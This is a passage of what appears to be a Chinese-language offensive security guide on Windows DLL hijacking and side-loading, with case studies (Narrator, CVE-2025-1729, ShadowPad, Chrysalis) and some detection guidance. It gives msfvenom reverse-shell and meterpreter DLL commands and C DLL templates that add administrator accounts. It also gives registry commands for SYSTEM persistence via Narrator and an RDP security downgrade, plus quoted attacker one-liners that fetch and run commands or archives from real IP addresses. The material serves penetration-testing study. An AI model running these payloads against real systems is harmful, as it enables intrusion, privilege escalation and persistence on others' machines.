for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

你还可以通过以下方式检查可执行文件的导入项和 dll 的导出项：

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

有关如何利用对 **System Path 文件夹**的写入权限，**滥用 DLL Hijacking 提升权限**的完整指南，请参阅：


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>自动化工具

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)会检查你是否对系统 PATH 中的任何文件夹拥有写入权限。\
其他可用于发现此漏洞的自动化工具包括 **PowerSploit 函数**：_Find-ProcessDLLHijack_、_Find-PathDLLHijack_ 和 _Write-HijackDll。_

### <span class="translation-source-anchor" id="example"></span>示例

如果发现了可利用的场景，要成功利用它，最重要的事情之一就是 **创建一个至少导出了可执行文件将从中导入的所有函数的 DLL**。另外，请注意，DLL 劫持可用于[从中完整性级别提升到高完整性级别 **（绕过 UAC）**](../../authentication-credentials-uac-and-efs/index.html#uac)，或从[ **高完整性级别提升到 SYSTEM**](../index.html#from-high-integrity-to-system)**。** 你可以在这篇聚焦于通过 DLL 劫持实现执行的研究文章中找到 **如何创建有效 DLL** 的示例：[**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**。**\
此外，在 **下一**节中，你可以找到一些 **基础 DLL 代码**，它们可能适合用作 **模板**，或用于创建 **导出了非必需函数的 DLL**。

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**创建和编译 DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL 代理**

基本上，**DLL 代理**是一种 DLL，既能在加载时**执行你的恶意代码**，又能通过**将所有调用转发给真正的库**来**暴露接口**并按**预期** **工作**。

使用工具 [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) 或 [**Spartacus**](https://github.com/Accenture/Spartacus)，你可以**指定一个可执行文件并选择要代理的库**，然后**生成一个代理 dll**；也可以**指定 DLL** 并**生成一个代理 dll**。

### **Meterpreter**

**获取反向 shell（x64）：**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**获取一个 meterpreter (x86)：**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**创建用户（x86，我没有看到 x64 版本）：**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>自行编写

在许多情况下，你编译的 DLL 必须 **导出受害进程导入的每一个函数**。如果缺少必需的导出函数，二进制文件就无法解析该函数，利用也会失败。

<details>
<summary>C DLL 模板 (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>包含创建用户操作的 C++ DLL 示例</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>带线程入口的替代 C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>通过导出函数触发初始化的 NativeAOT DLL

无需显式实现 `DllMain`，即可使用自包含的 **.NET NativeAOT 共享库** 作为植入的原生 DLL。使用 `[UnmanagedCallersOnly(EntryPoint = "...")]` 导出静态 C# 方法；当原生宿主调用这些由编译器生成的入口点之一时，NativeAOT 会初始化模块，并在导出的 C# 方法体执行之前运行 `[ModuleInitializer]` 方法。生成的文件不需要单独安装 .NET 运行时。<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

该 DLL 仍需提供所选宿主实际调用的 **导出名称和 ABI 兼容的函数签名**。最小化的桩函数可能足以触发初始化，但缺少导出函数可能导致加载失败，而错误的函数签名可能破坏调用。枚举宿主导入的函数，并在将生成文件重命名为宿主预期的依赖项名称之前，使用 `dumpbin /exports payload.dll` 验证结果。<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>最小化的 NativeAOT 导出 DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

将项目配置为自包含的 Windows 原生共享库：<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

将重命名后的 DLL 放在复制的易受攻击可执行文件旁边，并通过会调用兼容导出函数的代码路径启动宿主程序。这种初始化函数方案避免了直接在 `DllMain` 中执行复杂操作，但 DLL 侧加载的前提条件没有改变：加载器必须按名称解析依赖项、选择应用程序目录，且不能先通过 KnownDLLs、已加载的模块、SxS 重定向或受限的 `LOAD_LIBRARY_SEARCH_*` 标志满足该依赖项。<sup>[[26]](#references)[[30]](#references)</sup>

有关常规原生模板，请参阅 [Windows C 载荷](../windows-c-payloads.md)。侧加载的第一阶段随后可能执行[进程空洞化](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe)，但那是一种独立的注入技术，而非 DLL 解析的一部分。

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>检测：伪装 DLL 的库加载

当加载的文件未经 Microsoft 签名，且其文件名与 Elastic 缓存的 Windows/系统 DLL 名称清单中的名称重合时，Elastic Defend 9.5.0 会为库加载事件添加 `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`。这将文件名清单比对、系统位置和签名分析移入终端传感器；因此，核心 EQL 可以简化为：<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

将这一富化信息视为高价值的切入点，而非单独的证据。当已签名的宿主程序从自身的**用户可写**目录加载该 DLL、该 DLL 未签名或不受信任，且 `dll.Ext.relative_file_creation_time` 表明它是在加载前不久创建的，可信度就会提高。排除规则应限定为精确匹配的发布者 + 宿主进程 + 安装路径；不要全局忽略重名的 DLL，因为合法安装程序和应用也可能随附名称类似系统 DLL 的私有库。<sup>[[26]](#references)</sup>

对于没有这项富化信息的传感器，可通过关联重名 DLL、非系统加载路径、缺失或不受信任的 Microsoft 签名，以及较短的文件创建到加载间隔，来近似识别这种行为。这需要维护一份 DLL 名称清单，并针对 `%SystemRoot%\\System32`、`SysWOW64`、`WinSxS` 和其他获准的部署路径设置范围严格的排除规则。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>案例研究：Narrator OneCore TTS 本地化 DLL 劫持（辅助功能/辅助技术）

Windows Narrator.exe 启动时仍会探测一个路径可预测、与语言相关的本地化 DLL；攻击者可以劫持它，以执行任意代码并实现持久化。<sup>[[7]](#references)</sup>

关键事实
- 探测路径（当前版本）：`%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll`（EN-US）。
- 旧版路径（较早版本）：`%windir%\System32\speech\engine\tts\msttslocenus.dll`。
- 如果攻击者在 OneCore 路径下放置了一个自己可写入的 DLL，该 DLL 就会被加载，并执行 `DllMain(DLL_PROCESS_ATTACH)`。无需导出函数。

使用 Procmon 发现
- 筛选条件：`Process Name is Narrator.exe`，且 `Operation is Load Image` 或 `CreateFile`。
- 启动 Narrator，观察其尝试加载上述路径。

最小化 DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC 静默
- 简单粗暴的劫持会发出声音或使 UI 显眼。要保持静默，可在附加时枚举 Narrator 的线程，打开主线程（`OpenThread(THREAD_SUSPEND_RESUME)`）并对其调用 `SuspendThread`；随后在自己的线程中继续执行。完整代码见 PoC。<sup>[[8]](#references)</sup>

通过辅助功能配置触发并实现持久化
- 用户上下文（HKCU）：`reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM（HKLM）：`reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- 完成上述配置后，启动 Narrator 就会加载植入的 DLL。在安全桌面（登录屏幕）上，按 CTRL+WIN+ENTER 启动 Narrator；你的 DLL 将在安全桌面上以 SYSTEM 身份执行。

通过 RDP 触发的 SYSTEM 执行（横向移动）
- 允许使用传统 RDP 安全层：`reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- 通过 RDP 连接到目标主机，在登录屏幕上按 CTRL+WIN+ENTER 启动 Narrator；你的 DLL 将在安全桌面上以 SYSTEM 身份执行。
- RDP 会话关闭时，执行便会停止——请及时注入或迁移。

自带辅助功能工具（BYOA）
- 你可以克隆内置辅助功能工具（AT）的注册表项（例如 CursorIndicator），将其编辑为指向任意二进制文件或 DLL，导入该注册表项，然后将 `configuration` 设置为该 AT 的名称。这样便可通过辅助功能框架代理执行任意代码。

注意事项
- 在 `%windir%\System32` 下写入文件以及更改 HKLM 值都需要管理员权限。
- 所有载荷逻辑都可以放在 `DLL_PROCESS_ATTACH` 中；不需要导出函数。

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>案例研究：CVE-2025-1729——利用 TPQMAssistant.exe 提升权限

本案例展示了 Lenovo TrackPoint Quick Menu（`TPQMAssistant.exe`）中的 **幻影 DLL 劫持**，该漏洞编号为 **CVE-2025-1729**。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>漏洞详情

- **组件**：位于 `C:\ProgramData\Lenovo\TPQM\Assistant\` 的 `TPQMAssistant.exe`。
- **计划任务**：`Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` 每天上午 9:30 在已登录用户的上下文中运行。
- **目录权限**：`CREATOR OWNER` 对该目录具有写入权限，使本地用户能够在其中放置任意文件。
- **DLL 搜索行为**：程序会先尝试从其工作目录加载 `hostfxr.dll`；如果该文件不存在，则记录“NAME NOT FOUND”，表明本地目录具有搜索优先权。

### <span class="translation-source-anchor" id="exploit-implementation"></span>漏洞利用实现

攻击者可以在同一目录中放置恶意的 `hostfxr.dll` 存根，利用缺失的 DLL 在该用户的上下文中执行代码：

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>攻击流程

1. 以标准用户身份，将 `hostfxr.dll` 放入 `C:\ProgramData\Lenovo\TPQM\Assistant\`。
2. 等待计划任务在上午 9:30 以当前用户的身份运行。
3. 如果任务执行时有管理员登录，恶意 DLL 就会在该管理员的会话中以中等完整性级别运行。
4. 串联常见的 UAC 绕过技术，将权限从中等完整性级别提升至 SYSTEM 权限。

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>案例研究：MSI CustomAction 投放程序 + 通过已签名宿主进行 DLL 侧加载（wsc_proxy.exe）

威胁行为者经常将基于 MSI 的投放程序与 DLL 侧加载结合使用，以便在受信任的已签名进程中执行载荷。<sup>[[10]](#references)</sup>

攻击链概览
- 用户下载 MSI。安装程序的 GUI 安装过程中，一个 CustomAction 静默运行（例如 LaunchApplication 或 VBScript 操作），从嵌入的资源中重构下一阶段载荷。
- 投放程序将一个合法的已签名 EXE 和一个恶意 DLL 写入同一目录（示例组合：由 Avast 签名的 wsc_proxy.exe + 攻击者控制的 wsc.dll）。
- 已签名 EXE 启动时，Windows DLL 搜索顺序会优先从工作目录加载 wsc.dll，从而在已签名的父进程下执行攻击者代码（ATT&CK T1574.001）。

MSI 分析（需要查找什么）
- CustomAction 表：
  - 查找运行可执行文件或 VBScript 的条目。可疑模式示例：LaunchApplication 在后台执行嵌入的文件。
  - 在 Orca（Microsoft Orca.exe）中，检查 CustomAction、InstallExecuteSequence 和 Binary 表。
- MSI CAB 中嵌入或拆分的载荷：
  - 管理安装模式提取：msiexec /a package.msi /qb TARGETDIR=C:\out
  - 或使用 lessmsi：lessmsi x package.msi C:\out
  - 查找由 VBScript CustomAction 拼接并解密的多个小片段。常见流程：

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

实际操作：使用 wsc_proxy.exe 进行侧载
- 将以下两个文件放在同一文件夹中：
  - wsc_proxy.exe：合法的已签名宿主程序（Avast）。该进程会尝试按名称从其所在目录加载 wsc.dll。
  - wsc.dll：攻击者的 DLL。如果不需要特定的导出函数，仅使用 DllMain 即可；否则，应构建一个代理 DLL，将所需的导出函数转发到真正的库，同时在 DllMain 中运行载荷。
- 构建一个最简 DLL 载荷：

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- 对于导出函数要求，使用代理框架（例如 DLLirant/Spartacus）生成一个既能转发调用又能执行载荷的 DLL。

- 此技术依赖宿主二进制文件按 DLL 名称解析依赖项。如果宿主使用绝对路径或安全加载标志（例如 LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories），劫持可能失败。
- KnownDLLs、SxS 和转发导出都可能影响加载优先级，在选择宿主二进制文件和导出函数集时必须予以考虑。

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>签名三件套与加密载荷（ShadowPad 案例研究）

Check Point 描述了 Ink Dragon 如何使用**三个文件组成的三件套**部署 ShadowPad，使其融入合法软件，同时让核心载荷在磁盘上保持加密状态：<sup>[[12]](#references)</sup>

1. **带签名的宿主 EXE** – 攻击者滥用 AMD、Realtek 或 NVIDIA 等厂商的可执行文件（`vncutil64.exe`、`ApplicationLogs.exe`、`msedge_proxyLog.exe`）。攻击者将可执行文件重命名，使其看起来像 Windows 二进制文件（例如 `conhost.exe`），但其 Authenticode 签名仍然有效。
2. **恶意加载器 DLL** – 以预期的名称（`vncutil64loc.dll`、`atiadlxy.dll`、`msedge_proxyLogLOC.dll`）放置在 EXE 旁边。该 DLL 通常是经过 ScatterBrain 框架混淆的 MFC 二进制文件；它唯一的任务是找到加密数据块、将其解密，并通过反射式加载将 ShadowPad 映射到内存中。
3. **加密载荷数据块** – 通常以 `<name>.tmp` 的形式存储在同一目录中。将解密后的载荷映射到内存后，加载器会删除 TMP 文件，以销毁取证证据。

攻击手法要点：

* 重命名带签名的 EXE（同时保留 PE 头中原有的 `OriginalFileName`）可以让它伪装成 Windows 二进制文件，同时保留厂商签名。因此，可以效仿 Ink Dragon 的做法，投放看起来像 `conhost.exe`、实则是 AMD/NVIDIA 实用程序的二进制文件。
* 由于可执行文件仍被视为可信，大多数允许列表控制措施只要求将恶意 DLL 放在它旁边。重点定制加载器 DLL；带签名的宿主程序通常可以不经修改直接运行。
* ShadowPad 的解密器要求 TMP 数据块与加载器位于同一目录，且文件可写，以便在完成映射后将文件内容清零。在载荷加载完成前，保持目录可写；载荷进入内存后，就可以安全地删除 TMP 文件，以满足行动安全要求。

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS 暂存器与分阶段归档文件旁加载链（finger → tar/curl → WMI）

攻击者将 DLL 旁加载与 LOLBAS 结合使用，使磁盘上唯一的自定义工件成为放在可信 EXE 旁边的恶意 DLL：<sup>[[1]](#references)</sup>

- **远程命令加载器（Finger）：** 隐藏运行的 PowerShell 启动 `cmd.exe /c`，从 Finger 服务器获取命令，并通过管道将其传给 `cmd`：

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` 获取 TCP/79 文本；`| cmd` 执行服务器响应，使操作人员能够在服务器端轮换第二阶段载荷。

- **内置下载与解压：** 下载一个使用无害扩展名的压缩包，将其解压，并把用于侧载的目标文件和 DLL 放到 `%LocalAppData%` 下的一个随机文件夹中：

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` 隐藏进度信息并跟随重定向；`tar -xf` 使用 Windows 内置的 tar。

- **通过 WMI/CIM 启动：** 通过 WMI 启动该 EXE，使遥测数据显示一个由 CIM 创建的进程，同时该进程加载同目录下的 DLL：

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - 适用于优先加载本地 DLL 的二进制文件（例如 `intelbq.exe`、`nearby_share.exe`）；载荷（例如 Remcos）会以受信任的名称运行。

- **检测：** 当 `forfiles` 的参数中同时出现 `/p`、`/m` 和 `/c` 时发出警报；这种组合在管理员脚本之外并不常见。


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>案例研究：NSIS 投放程序 + Bitdefender Submission Wizard 侧加载（Chrysalis）

近期一次 Lotus Blossom 入侵滥用受信任的更新链，投递了一个由 NSIS 打包的投放程序，该程序为 DLL 侧加载和完全在内存中运行的载荷做准备。<sup>[[13]](#references)</sup>

攻击流程
- `update.exe`（NSIS）创建 `%AppData%\Bluetooth`，将其标记为 **HIDDEN**，投放重命名后的 Bitdefender Submission Wizard 程序 `BluetoothService.exe`、恶意 `log.dll` 和加密数据块 `BluetoothService`，然后启动该 EXE。
- 宿主 EXE 导入 `log.dll` 并调用 `LogInit`/`LogWrite`。`LogInit` 通过内存映射加载该数据块；`LogWrite` 使用基于自定义 LCG 的流对其解密（常量为 **0x19660D** / **0x3C6EF35F**，密钥材料由先前的哈希派生），用明文 shellcode 覆盖缓冲区，释放临时资源，然后跳转执行该 shellcode。
- 为避免使用 IAT，加载器以 **FNV-1a 基数 0x811C9DC5 + 质数 0x1000193** 对导出名称进行哈希处理，再应用 Murmur 风格的雪崩混合（**0x85EBCA6B**），并与加盐的目标哈希值进行比较。

主 shellcode（Chrysalis）
- 使用密钥 `gQ2JR&9;`，经过五轮重复的加法/XOR/减法运算解密一个类似 PE 的主模块，然后动态加载 `Kernel32.dll` → `GetProcAddress`，完成导入解析。
- 运行时通过逐字符的位旋转/XOR 变换重建 DLL 名称字符串，然后加载 `oleaut32`、`advapi32`、`shlwapi`、`user32`、`wininet`、`ole32`、`shell32`。
- 使用第二个解析器遍历 **PEB → InMemoryOrderModuleList**，以 4 字节为单位解析各导出表并进行 Murmur 风格的混合；只有在找不到哈希值时才回退到 `GetProcAddress`。

嵌入式配置与 C2
- 配置位于投放的 `BluetoothService` 文件中的 **偏移量 0x30808** 处（大小为 **0x980**），使用密钥 `qwhvb^435h&*7` 进行 RC4 解密后，可得到 C2 URL 和 User-Agent。
- 信标构建以点号分隔的主机信息，前置标签 `4Q`，然后使用密钥 `vAuig34%^325hGV` 进行 RC4 加密，再通过 HTTPS 使用 `HttpSendRequestA` 发送。响应经 RC4 解密后，按标签分派处理（`4T` 执行 shell 命令、`4V` 执行进程、`4W/4X` 写入文件、`4Y` 读取/外传、`4\\` 卸载、`4` 枚举驱动器/文件及分块传输相关操作）。
- 执行模式由命令行参数控制：无参数 = 安装持久化机制（服务/Run 注册表项），指向 `-i`；`-i` 使用 `-k` 重新启动自身；`-k` 跳过安装并运行载荷。

观察到的另一种加载器
- 同一次入侵还投放了 Tiny C Compiler，并在 `C:\ProgramData\USOShared\` 中执行 `svchost.exe -nostdlib -run conf.c`，其旁边放有 `libtcc.dll`。攻击者提供的 C 源代码内嵌 shellcode，经编译后在内存中运行，无需将 PE 写入磁盘。可通过以下方式复现：

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- 这个基于 TCC 的编译并运行阶段在运行时导入 `Wininet.dll`，并从硬编码 URL 拉取第二阶段 shellcode，形成一个伪装成编译器运行过程的灵活加载器。

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>通过导出代理和宿主线程驻留实现签名宿主侧加载

一些 DLL 侧加载链加入了 **稳定性设计**，使合法宿主在加载恶意 DLL 后不会崩溃，而是保持运行足够长的时间，以便顺利加载后续阶段。<sup>[[11]](#references)</sup>

观察到的模式
- 将可信 EXE 与恶意 DLL 放在一起，并让恶意 DLL 使用预期的依赖项名称，例如 `version.dll`。
- 恶意 DLL 将 **所有预期导出函数代理** 到真正的系统 DLL（例如 `%SystemRoot%\\System32\\version.dll`），使导入解析仍能成功，宿主进程也能继续工作。
- 加载后，恶意 DLL **修补宿主入口点**，使主线程进入无限 `Sleep` 循环，而不是退出或执行会终止进程的代码路径。
- 新线程执行真正的恶意操作：解密下一阶段 DLL 的名称或路径（常用 RC4/XOR），然后通过 `LoadLibrary` 加载它。

为什么这很重要
- 常规 DLL 代理可保持 API 兼容性，但不能保证宿主存活足够长的时间来运行后续阶段。
- 让主线程停留在 `Sleep(INFINITE)` 中，是使签名进程保持驻留的一种简单方法；与此同时，加载器可在工作线程中执行解密、暂存或网络引导。
- 如果值得关注的行为发生在宿主入口点被修补、辅助线程启动之后，那么只搜寻可疑的 `DllMain` 就会漏掉这种模式。

最简工作流程
1. 复制签名宿主 EXE，并确定它会从本地目录解析加载哪个 DLL。
2. 构建一个导出相同函数、并将调用转发给合法 DLL 的代理 DLL。
3. 在 `DllMain(DLL_PROCESS_ATTACH)` 中创建工作线程。
4. 在该线程中修补宿主入口点或主线程启动例程，使其循环调用 `Sleep`。
5. 解密下一阶段 DLL 的名称或配置，并调用 `LoadLibrary`，或者手动映射载荷。

防御性排查线索
- 签名进程从自身的应用程序目录而非 `System32` 加载 `version.dll` 或类似的常见库。
- 映像加载后不久，进程入口点处出现内存补丁，尤其是将跳转或调用重定向到 `Sleep`/`SleepEx` 的补丁。
- 代理 DLL 创建的线程立即对名称经过解密的第二个 DLL 调用 `LoadLibrary`。
- 完整导出代理 DLL 被放在可写暂存目录中的厂商可执行文件旁边，例如 `ProgramData`、`%TEMP%` 或解压后的归档文件路径。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Red Canary – 情报洞察：2026 年 1 月](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - 利用 TPQMAssistant.exe 提权](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT：DLL 劫持](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows 中的 DLL 劫持：简单的 C 语言示例](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore 部署针对欧洲的新型恶意软件](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility：当 DLL 劫持遇上 Windows 辅助工具](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals 进程监视器](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – 数字替身：传播 Gh0st RAT 的不断演变的冒充活动剖析](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – 利益交汇：针对某东南亚政府的威胁集群分析](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – 深入 Ink Dragon：揭示隐蔽攻击行动的中继网络与内部运作机制](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis 后门：深入剖析 Lotus Blossom 的工具集](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL 劫持链](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – 追踪伊朗 APT Screening Serpens 在 2026 年的间谍活动](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – 速度与激情：伊朗冲突期间 Nimbus Manticore 的行动](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – 任务操作](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 针对东南亚政府和关键基础设施](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – 使用 Elastic Defend 9.5.0 重现并检测 Windows DLL 搜索顺序劫持](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – 使用 Native AOT 构建本机库](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
